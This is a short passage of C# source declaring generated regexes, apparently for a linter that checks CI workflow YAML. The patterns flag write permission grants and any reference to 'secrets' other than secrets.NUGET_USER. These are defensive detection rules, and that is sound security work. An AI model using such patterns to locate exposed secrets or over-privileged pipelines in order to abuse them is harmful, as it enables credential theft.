    [GeneratedRegex(@"^(?<column>\s*(-\s+)?)[^\s#][^#]*:\s+[|>][0-9+-]*\s*(#.*)?$")]
    private static partial Regex BlockScalarKey();

    [GeneratedRegex(@":\s*write(-all)?\s*([,}]|$)")]
    private static partial Regex WriteGrant();

    [GeneratedRegex(@"\s#.*$")]
    private static partial Regex TrailingComment();

    [GeneratedRegex(@"\bsecrets\b(?!\.NUGET_USER\b)")]
    private static partial Regex OtherSecret();

    [GeneratedRegex(@"\bsecrets\b")]
    private static partial Regex AnySecret();
}
